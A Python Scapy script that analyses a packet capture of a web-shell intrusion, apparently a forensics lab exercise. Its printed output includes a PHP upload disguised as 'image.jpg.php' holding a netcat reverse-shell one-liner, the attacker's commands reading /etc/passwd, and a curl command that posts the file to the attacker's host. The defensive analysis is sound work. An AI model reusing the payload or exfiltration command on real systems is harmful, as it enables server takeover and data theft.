from scapy.all import *

load_layer("http")

packets = sniff(offline="c116-WebStrike.pcap")

statistics = defaultdict(Counter)
open_ports = []

for packet in packets:
    if packet.haslayer(IP):
        statistics[packet[IP].src][0] += 1
    else:
        statistics[packet[Ether].src][0] += 1
    if packet.haslayer(TCP) and packet[TCP].flags == 2:
        statistics["open-tcp-" + packet[IP].src][packet[TCP].dport] += 1
    elif packet.haslayer(TCP) and packet[TCP].flags & 2:
        if packet[TCP].sport not in open_ports:
            open_ports.append(packet[IP].src + ":" + str(packet[TCP].sport))
    elif packet.haslayer(UDP):
        statistics["udp-" + packet[IP].src][packet[UDP].dport] += 1
    elif packet.haslayer(ICMP):
        statistics["icmp-" + packet[IP].src][0] += 1

from pprint import pprint
pprint(statistics)

'''
defaultdict(<class 'collections.Counter'>,
            {'117.11.88.124': Counter({0: 194}),
             '24.49.63.79': Counter({0: 161}),
             'open-tcp-117.11.88.124': Counter({80: 16}),
             'open-tcp-24.49.63.79': Counter({8080: 1, 443: 1})})
'''

for packet in packets:
    if packet.haslayer(HTTPRequest):
        print(strftime("%Y-%m-%d %H:%M:%S", gmtime(float(packet.time))), packet[IP].src, packet[TCP].dport, packet[HTTPRequest].Method, packet[HTTPRequest].Path, packet[HTTPRequest].User_Agent)

r'''
2023-11-30 18:43:28 117.11.88.124 80 b'GET' b'/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:28 117.11.88.124 80 b'GET' b'/favicon.ico' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:32 117.11.88.124 80 b'GET' b'/products/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:32 117.11.88.124 80 b'GET' b'/products/images/product1.jpg' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:32 117.11.88.124 80 b'GET' b'/products/images/product2.jpg' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:41 117.11.88.124 80 b'GET' b'/about/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:46 117.11.88.124 80 b'GET' b'/reviews/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:43:55 117.11.88.124 80 b'POST' b'/reviews/upload.php' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:18 117.11.88.124 80 b'POST' b'/reviews/upload.php' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:25 117.11.88.124 80 b'GET' b'/admin/uploads' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:31 117.11.88.124 80 b'GET' b'/uploads' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:38 117.11.88.124 80 b'GET' b'/admin/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:43 117.11.88.124 80 b'GET' b'/reviews/uploads' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:43 117.11.88.124 80 b'GET' b'/reviews/uploads/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:43 117.11.88.124 80 b'GET' b'/icons/blank.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:43 117.11.88.124 80 b'GET' b'/icons/back.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:43 117.11.88.124 80 b'GET' b'/icons/image2.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:44:52 117.11.88.124 80 b'GET' b'/reviews/uploads/image.jpg.php' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:48:16 117.11.88.124 80 b'GET' b'/reviews/uploads/' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:48:16 117.11.88.124 80 b'GET' b'/icons/blank.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:48:16 117.11.88.124 80 b'GET' b'/icons/back.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
2023-11-30 18:48:16 117.11.88.124 80 b'GET' b'/icons/image2.gif' b'Mozilla/5.0 (X11; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/115.0'
'''

for packet in packets:
    if packet.haslayer(Raw):
        print(strftime("%Y-%m-%d %H:%M:%S", gmtime(float(packet.time))), packet[IP].src, packet[TCP].dport, raw(packet[Raw]))

r'''
2023-11-30 18:43:28 24.49.63.79 43848 b'<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="UTF-8">\n    <title>Online Store</title>\n</head>\n<body>\n    <header>\n        <nav>\n            <ul>\n                <li><a href="/">Home</a></li>\n                <li><a href="/products/">Products</a></li>\n                <li><a href="/about/">About</a></li>\n                <li><a href="/reviews/">Reviews</a></li>\n            </ul>\n        </nav>\n    </header>\n\n    <main>\n        <section class="hero">\n            <h1>Welcome to Our Online Store</h1>\n            <p>Find the best deals on your favorite products!</p>\n            <a href="/products/" class="btn">Shop Now</a>\n        </section>\n\n        <!-- Additional sections or content can be added here -->\n    </main>\n\n    <footer>\n        <p>&copy; 2023 Online Store. All Rights Reserved.</p>\n    </footer>\n</body>\n</html>\n'
2023-11-30 18:43:28 24.49.63.79 43848 b'<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">\n<html><head>\n<title>404 Not Found</title>\n</head><body>\n<h1>Not Found</h1>\n<p>The requested URL was not found on this server.</p>\n<hr>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:43:32 24.49.63.79 43848 b'<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="UTF-8">\n    <title>Our Products</title>\n</head>\n<body>\n    <header>\n        <nav>\n            <ul>\n                <li><a href="/">Home</a></li>\n                <li><a href="/products/">Products</a></li>\n                <li><a href="/about/">About</a></li>\n                <li><a href="/reviews/">Reviews</a></li>\n            </ul>\n        </nav>\n    </header>\n\n    <main>\n        <section class="products">\n            <h1>Our Products</h1>\n\n            <div class="product">\n                <img src="images/product1.jpg" alt="Product 1">\n                <h2>Product 1</h2>\n                <p>Description of Product 1.</p>\n                <p>Price: $XX.XX</p>\n                <a href="#" class="btn">View Details</a>\n            </div>\n\n            <div class="product">\n                <img src="images/product2.jpg" alt="Product 2">\n                <h2>Product 2</h2>\n                <p>Description of Product 2.</p>\n                <p>Price: $XX.XX</p>\n                <a href="#" class="btn">View Details</a>\n            </div>\n\n            <!-- Add more products as needed -->\n        </section>\n    </main>\n\n    <footer>\n        <p>&copy; 2023 Online Store. All Rights Reserved.</p>\n    </footer>\n</body>\n</html>\n'
2023-11-30 18:43:41 24.49.63.79 49896 b'<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="UTF-8">\n    <title>About Us</title>\n</head>\n<body>\n    <header>\n        <nav>\n            <ul>\n                <li><a href="/">Home</a></li>\n                <li><a href="/products/">Products</a></li>\n                <li><a href="/about/">About</a></li>\n                <li><a href="/reviews/">Reviews</a></li>\n            </ul>\n        </nav>\n    </header>\n\n    <main>\n        <section class="about">\n            <h1>About Us</h1>\n\n            <p>Welcome to our online store! We strive to provide the best products and services to our customers. Our mission is to...</p>\n\n            <h2>Our Team</h2>\n            <p>We are a dedicated team of professionals passionate about delivering high-quality products and exceptional customer experiences.</p>\n\n            <h2>Our Values</h2>\n            <p>At our core, we value integrity, innovation, and customer satisfaction. Our commitment to...</p>\n        </section>\n    </main>\n\n    <footer>\n        <p>&copy; 2023 Online Store. All Rights Reserved.</p>\n    </footer>\n</body>\n</html>\n'
2023-11-30 18:43:46 24.49.63.79 49902 b'<!DOCTYPE html>\n<html lang="en">\n<head>\n    <meta charset="UTF-8">\n    <title>Customer Review Form</title>\n</head>\n<body>\n    <h1>Customer Review Form</h1>\n\n    <form action="upload.php" method="post" enctype="multipart/form-data">\n        <label for="name">Your Name:</label>\n        <input type="text" id="name" name="name" required><br><br>\n\n        <label for="email">Your Email:</label>\n        <input type="email" id="email" name="email" required><br><br>\n\n        <label for="review">Your Review:</label><br>\n        <textarea id="review" name="review" rows="4" cols="50" required></textarea><br><br>\n\n        <label for="uploadedFile">Upload Image/File:</label>\n        <input type="file" id="uploadedFile" name="uploadedFile"><br><br>\n\n        <input type="submit" value="Submit Review">\n    </form>\n</body>\n</html>\n'
2023-11-30 18:43:55 117.11.88.124 80 b'-----------------------------240702681933131672661702936221\r\nContent-Disposition: form-data; name="name"\r\n\r\nasd\r\n-----------------------------240702681933131672661702936221\r\nContent-Disposition: form-data; name="email"\r\n\r\nasd@asd.com\r\n-----------------------------240702681933131672661702936221\r\nContent-Disposition: form-data; name="review"\r\n\r\nasd\r\n-----------------------------240702681933131672661702936221\r\nContent-Disposition: form-data; name="uploadedFile"; filename="image.php"\r\nContent-Type: application/x-php\r\n\r\n<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 117.11.88.124 8080 >/tmp/f"); ?>\n\r\n-----------------------------240702681933131672661702936221--\r\n'
2023-11-30 18:43:55 24.49.63.79 48796 b'Invalid file format.'
2023-11-30 18:44:18 117.11.88.124 80 b'-----------------------------26176590812480906864292095114\r\nContent-Disposition: form-data; name="name"\r\n\r\nasd\r\n-----------------------------26176590812480906864292095114\r\nContent-Disposition: form-data; name="email"\r\n\r\nasd@asd.com\r\n-----------------------------26176590812480906864292095114\r\nContent-Disposition: form-data; name="review"\r\n\r\nasd\r\n-----------------------------26176590812480906864292095114\r\nContent-Disposition: form-data; name="uploadedFile"; filename="image.jpg.php"\r\nContent-Type: application/x-php\r\n\r\n<?php system ("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 117.11.88.124 8080 >/tmp/f"); ?>\n\r\n-----------------------------26176590812480906864292095114--\r\n'
2023-11-30 18:44:18 24.49.63.79 47580 b'File uploaded successfully'
2023-11-30 18:44:25 24.49.63.79 36270 b'<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">\n<html><head>\n<title>404 Not Found</title>\n</head><body>\n<h1>Not Found</h1>\n<p>The requested URL was not found on this server.</p>\n<hr>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:44:31 24.49.63.79 59340 b'<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">\n<html><head>\n<title>404 Not Found</title>\n</head><body>\n<h1>Not Found</h1>\n<p>The requested URL was not found on this server.</p>\n<hr>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:44:38 24.49.63.79 59350 b'<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">\n<html><head>\n<title>404 Not Found</title>\n</head><body>\n<h1>Not Found</h1>\n<p>The requested URL was not found on this server.</p>\n<hr>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:44:43 24.49.63.79 50118 b'<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">\n<html><head>\n<title>301 Moved Permanently</title>\n</head><body>\n<h1>Moved Permanently</h1>\n<p>The document has moved <a href="http://shoporoma.com/reviews/uploads/">here</a>.</p>\n<hr>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:44:43 24.49.63.79 50118 b'<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">\n<html>\n <head>\n  <title>Index of /reviews/uploads</title>\n </head>\n <body>\n<h1>Index of /reviews/uploads</h1>\n  <table>\n   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>\n   <tr><th colspan="5"><hr></th></tr>\n<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/reviews/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>\n<tr><td valign="top"><img src="/icons/image2.gif" alt="[IMG]"></td><td><a href="image.jpg.php">image.jpg.php</a></td><td align="right">2023-11-30 13:44  </td><td align="right">102 </td><td>&nbsp;</td></tr>\n   <tr><th colspan="5"><hr></th></tr>\n</table>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:44:43 24.49.63.79 50118 b'GIF89a\x14\x00\x16\x00\xa1\x00\x00\xff\xff\xff\xcc\xff\xff\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x01\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x02\x13\x8c\x8f\xa9\xcb\xed\x0f\xa3\x9c\xb4\xda\x8b\xb3\xde\xbc\xfb\x0f\x86I\x01\x00;'
2023-11-30 18:44:43 24.49.63.79 50122 b'GIF89a\x14\x00\x16\x00\xc2\x00\x00\xff\xff\xff\xcc\xff\xff\x99\x99\x99fff333\x00\x00\x00\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x01\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x03K\x18\xba\xdc\xfe#\x10\xf2j\x103S\xbb\xa2\xce\xdc\xf5i\x9c7N\x16v\x82\x90t\x06\x057*E\x1cnXm/\xfb\x92\xeb5FP\xf1\x03\xeax\xc6\xa4\x91\xa6l\x16(N\xa7 \xda\x8c\xc0\xa8:\x82@\x18\xd5V\x92\xde\xd0U\xfc\xe8\x91\xcf\x8b\x04\x00;'
2023-11-30 18:44:43 24.49.63.79 50134 b'GIF89a\x14\x00\x16\x00\xe3\x00\x00\xff\xff\xff\xff33\xcc\xff\xff\xcc\xcc\xcc\x99\x99\x99ffff\x00\x00333\x00\x99\xcc\x00\x993\x003f\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x02\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x04\x90\xf0\xc8I\xa7\xb8X\x1c\xc0\xbb\xdfGvm^I\x86\x19Yv*:\x02A,\x07\x03\xa0\xda\xd86\xcb\x06\xb0\x1c\xbf\xe0k\x17\xeb-\x8e\xc8\xc5\x90\xd8\xe3\x10\x9e\x04\xa5\x066KX\x135\x00T\xaa\x93%8\x03kV\xcb\x05\x0cb\xdf\xf0\x954\x88\xbe\x06\x06\x03\xf6j\xdd\x0c\x14\xeei\x87\xbe\x1e \xf0e,|\x05\x07\x08\x7fy7\x03\x07W\x84\x86\x87\x81\x1d\x8a\x13\x8e\x8f/+f\x94\x95z%~\x99\x80\x96\x1ew\n\xa3\xa4\x9f\x9b\x97%\x88\x07P\xac\xadO@\x19I\xb2\xb3R\x11\x00;'
2023-11-30 18:44:52 24.49.63.79 8080 b"/bin/sh: 0: can't access tty; job control turned off\n$ "
2023-11-30 18:44:57 117.11.88.124 54448 b'whoami\n'
2023-11-30 18:44:57 24.49.63.79 8080 b'www-data\n'
2023-11-30 18:44:57 24.49.63.79 8080 b'$ '
2023-11-30 18:45:02 117.11.88.124 54448 b'uname -a\n'
2023-11-30 18:45:02 24.49.63.79 8080 b'Linux ubuntu-virtual-machine 6.2.0-37-generic #38~22.04.1-Ubuntu SMP PREEMPT_DYNAMIC Thu Nov  2 18:01:13 UTC 2 x86_64 x86_64 x86_64 GNU/Linux\n'
2023-11-30 18:45:02 24.49.63.79 8080 b'$ '
2023-11-30 18:45:26 117.11.88.124 54448 b'pwd\n'
2023-11-30 18:45:26 24.49.63.79 8080 b'/var/www/html/reviews/uploads\n$ '
2023-11-30 18:45:32 117.11.88.124 54448 b'ls /home\n'
2023-11-30 18:45:32 24.49.63.79 8080 b'ubuntu\n'
2023-11-30 18:45:32 24.49.63.79 8080 b'$ '
2023-11-30 18:46:08 117.11.88.124 54448 b'cat /etc/passwd\n'
2023-11-30 18:46:08 24.49.63.79 8080 b'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\nbin:x:2:2:bin:/bin:/usr/sbin/nologin\nsys:x:3:3:sys:/dev:/usr/sbin/nologin\nsync:x:4:65534:sync:/bin:/bin/sync\ngames:x:5:60:games:/usr/games:/usr/sbin/nologin\nman:x:6:12:man:/var/cache/man:/usr/sbin/nologin\nlp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin\nmail:x:8:8:mail:/var/mail:/usr/sbin/nologin\nnews:x:9:9:news:/var/spool/news:/usr/sbin/nologin\nuucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin\nproxy:x:13:13:proxy:/bin:/usr/sbin/nologin\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nbackup:x:34:34:backup:/var/backups:/usr/sbin/nologin\nlist:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin\nirc:x:39:39:ircd:/run/ircd:/usr/sbin/nologin\ngnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin\nnobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin\nsystemd-network:x:100:102:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin\nsystemd-resolve:x:101:103:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin\nmessagebus:x:102:105::/nonexistent:/usr/sbin/nologin\nsystemd-timesync:x:103:106:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin\nsyslog:x:104:111::/home/syslog:/usr/sbin/nologin\n_apt:x:105:65534::/nonexistent:/usr/sbin/nologin\ntss:x:106:113:TPM software stack,,,:/var/lib/tpm:/bin/false\nuuidd:x:107:116::/run/uuidd:/usr/sbin/nologin\nsystemd-oom:x:108:117:systemd Userspace OOM Killer,,,:/run/syste'
2023-11-30 18:46:08 24.49.63.79 8080 b'md:/usr/sbin/nologin\ntcpdump:x:109:118::/nonexistent:/usr/sbin/nologin\navahi-autoipd:x:110:119:Avahi autoip daemon,,,:/var/lib/avahi-autoipd:/usr/sbin/nologin\nusbmux:x:111:46:usbmux daemon,,,:/var/lib/usbmux:/usr/sbin/nologin\ndnsmasq:x:112:65534:dnsmasq,,,:/var/lib/misc:/usr/sbin/nologin\nkernoops:x:113:65534:Kernel Oops Tracking Daemon,,,:/:/usr/sbin/nologin\navahi:x:114:121:Avahi mDNS daemon,,,:/run/avahi-daemon:/usr/sbin/nologin\ncups-pk-helper:x:115:122:user for cups-pk-helper service,,,:/home/cups-pk-helper:/usr/sbin/nologin\nrtkit:x:116:123:RealtimeKit,,,:/proc:/usr/sbin/nologin\nwhoopsie:x:117:124::/nonexistent:/bin/false\nsssd:x:118:125:SSSD system user,,,:/var/lib/sss:/usr/sbin/nologin\nspeech-dispatcher:x:119:29:Speech Dispatcher,,,:/run/speech-dispatcher:/bin/false\nfwupd-refresh:x:120:126:fwupd-refresh user,,,:/run/systemd:/usr/sbin/nologin\nnm-openvpn:x:121:127:NetworkManager OpenVPN,,,:/var/lib/openvpn/chroot:/usr/sbin/nologin\nsaned:x:122:129::/var/lib/saned:/usr/sbin/nologin\ncolord:x:123:130:colord colour management daemon,,,:/var/lib/colord:/usr/sbin/nologin\ngeoclue:x:124:131::/var/lib/geoclue:/usr/sbin/nologin\npulse:x:125:132:PulseAudio daemon,,,:/run/pulse:/usr/sbin/nologin\ngnome-initial-setup:x:126:65534::/run/gnome-initial-setup/:/bin/false\nhplip:x:127:7:HPLIP system user,,,:/run/hplip:/bin/false\ngdm:x:128:134:Gnome Display Manager:/var/lib/gdm3:/bin/false\nubuntu:x:1000:1000:ubuntu,,,:/home/ubuntu:/bin/bash\n'
2023-11-30 18:46:08 24.49.63.79 8080 b'$ '
2023-11-30 18:46:39 117.11.88.124 54448 b'curl -X POST -d /etc/passwd http://117.11.88.124:443/\n'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'% Tota'
2023-11-30 18:46:39 24.49.63.79 8080 b'l'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'  % Re'
2023-11-30 18:46:39 24.49.63.79 8080 b'ceived % Xferd  A'
2023-11-30 18:46:39 24.49.63.79 8080 b'verage Speed   Ti'
2023-11-30 18:46:39 24.49.63.79 8080 b'me    Time     Tim'
2023-11-30 18:46:39 24.49.63.79 8080 b'e  Current\n        '
2023-11-30 18:46:39 24.49.63.79 8080 b'                     '
2023-11-30 18:46:39 24.49.63.79 8080 b'    Dload  Upload '
2023-11-30 18:46:39 24.49.63.79 8080 b'  Total   Spent '
2023-11-30 18:46:39 24.49.63.79 8080 b'   Left  Speed\n\r  0  '
2023-11-30 18:46:39 24.49.63.79 8080 b'   0    0     0  '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' 0   '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'0'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'0'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'  0 --:-'
2023-11-30 18:46:39 24.49.63.79 8080 b'-'
2023-11-30 18:46:39 24.49.63.79 8080 b':-- --:--'
2023-11-30 18:46:39 24.49.63.79 8080 b':'
2023-11-30 18:46:39 24.49.63.79 8080 b'--'
2023-11-30 18:46:39 24.49.63.79 8080 b' --'
2023-11-30 18:46:39 24.49.63.79 8080 b':'
2023-11-30 18:46:39 24.49.63.79 8080 b'--:--  '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 443 b'POST / HTTP/1.1\r\nHost: 117.11.88.124:443\r\nUser-Agent: curl/7.81.0\r\nAccept: */*\r\nContent-Length: 11\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\n/etc/passwd'
2023-11-30 18:46:39 24.49.63.79 8080 b'  0'
2023-11-30 18:46:39 117.11.88.124 54438 b"HTTP/1.0 501 Unsupported method ('POST')\r\nServer: SimpleHTTP/0.6 Python/3.11.6\r\nDate: Thu, 30 Nov 2023 18:46:39 GMT\r\nConnection: close\r\nContent-Type: text/html;charset=utf-8\r\nContent-Length: 357\r\n\r\n"
2023-11-30 18:46:39 24.49.63.79 8080 b'\r'
2023-11-30 18:46:39 24.49.63.79 8080 b'100   36'
2023-11-30 18:46:39 24.49.63.79 8080 b'8'
2023-11-30 18:46:39 24.49.63.79 8080 b'  '
2023-11-30 18:46:39 24.49.63.79 8080 b'1'
2023-11-30 18:46:39 24.49.63.79 8080 b'00'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'  '
2023-11-30 18:46:39 24.49.63.79 8080 b'3'
2023-11-30 18:46:39 24.49.63.79 8080 b'57'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b' 1'
2023-11-30 18:46:39 24.49.63.79 8080 b'0'
2023-11-30 18:46:39 24.49.63.79 8080 b'0 '
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'  '
2023-11-30 18:46:39 24.49.63.79 8080 b'1'
2023-11-30 18:46:39 24.49.63.79 8080 b'1  '
2023-11-30 18:46:39 24.49.63.79 8080 b'5677'
2023-11-30 18:46:39 24.49.63.79 8080 b'4'
2023-11-30 18:46:39 24.49.63.79 8080 b' '
2023-11-30 18:46:39 24.49.63.79 8080 b'  17'
2023-11-30 18:46:39 24.49.63.79 8080 b'$ '
2023-11-30 18:48:16 24.49.63.79 45256 b'<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">\n<html>\n <head>\n  <title>Index of /reviews/uploads</title>\n </head>\n <body>\n<h1>Index of /reviews/uploads</h1>\n  <table>\n   <tr><th valign="top"><img src="/icons/blank.gif" alt="[ICO]"></th><th><a href="?C=N;O=D">Name</a></th><th><a href="?C=M;O=A">Last modified</a></th><th><a href="?C=S;O=A">Size</a></th><th><a href="?C=D;O=A">Description</a></th></tr>\n   <tr><th colspan="5"><hr></th></tr>\n<tr><td valign="top"><img src="/icons/back.gif" alt="[PARENTDIR]"></td><td><a href="/reviews/">Parent Directory</a></td><td>&nbsp;</td><td align="right">  - </td><td>&nbsp;</td></tr>\n<tr><td valign="top"><img src="/icons/image2.gif" alt="[IMG]"></td><td><a href="image.jpg.php">image.jpg.php</a></td><td align="right">2023-11-30 13:44  </td><td align="right">102 </td><td>&nbsp;</td></tr>\n   <tr><th colspan="5"><hr></th></tr>\n</table>\n<address>Apache/2.4.52 (Ubuntu) Server at shoporoma.com Port 80</address>\n</body></html>\n'
2023-11-30 18:48:16 24.49.63.79 45256 b'GIF89a\x14\x00\x16\x00\xa1\x00\x00\xff\xff\xff\xcc\xff\xff\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x01\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x02\x13\x8c\x8f\xa9\xcb\xed\x0f\xa3\x9c\xb4\xda\x8b\xb3\xde\xbc\xfb\x0f\x86I\x01\x00;'
2023-11-30 18:48:16 24.49.63.79 45268 b'GIF89a\x14\x00\x16\x00\xc2\x00\x00\xff\xff\xff\xcc\xff\xff\x99\x99\x99fff333\x00\x00\x00\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x01\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x03K\x18\xba\xdc\xfe#\x10\xf2j\x103S\xbb\xa2\xce\xdc\xf5i\x9c7N\x16v\x82\x90t\x06\x057*E\x1cnXm/\xfb\x92\xeb5FP\xf1\x03\xeax\xc6\xa4\x91\xa6l\x16(N\xa7 \xda\x8c\xc0\xa8:\x82@\x18\xd5V\x92\xde\xd0U\xfc\xe8\x91\xcf\x8b\x04\x00;'
2023-11-30 18:48:16 24.49.63.79 45282 b'GIF89a\x14\x00\x16\x00\xe3\x00\x00\xff\xff\xff\xff33\xcc\xff\xff\xcc\xcc\xcc\x99\x99\x99ffff\x00\x00333\x00\x99\xcc\x00\x993\x003f\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00!\xfeNThis art is in the public domain. Kevin Hughes, kevinh@eit.com, September 1995\x00!\xf9\x04\x01\x00\x00\x02\x00,\x00\x00\x00\x00\x14\x00\x16\x00\x00\x04\x90\xf0\xc8I\xa7\xb8X\x1c\xc0\xbb\xdfGvm^I\x86\x19Yv*:\x02A,\x07\x03\xa0\xda\xd86\xcb\x06\xb0\x1c\xbf\xe0k\x17\xeb-\x8e\xc8\xc5\x90\xd8\xe3\x10\x9e\x04\xa5\x066KX\x135\x00T\xaa\x93%8\x03kV\xcb\x05\x0cb\xdf\xf0\x954\x88\xbe\x06\x06\x03\xf6j\xdd\x0c\x14\xeei\x87\xbe\x1e \xf0e,|\x05\x07\x08\x7fy7\x03\x07W\x84\x86\x87\x81\x1d\x8a\x13\x8e\x8f/+f\x94\x95z%~\x99\x80\x96\x1ew\n\xa3\xa4\x9f\x9b\x97%\x88\x07P\xac\xadO@\x19I\xb2\xb3R\x11\x00;'
'''

"""
https://ipinfo.io/117.11.88.124/json

{
  "ip": "117.11.88.124",
  "hostname": "dns124.online.tj.cn",
  "city": "Tianjin",
  "region": "Tianjin",
  "country": "CN",
  "loc": "39.1422,117.1767",
  "org": "AS4837 CHINA UNICOM China169 Backbone",
  "postal": "300000",
  "timezone": "Asia/Shanghai",
  "readme": "https://ipinfo.io/missingauth"
}
"""

'''
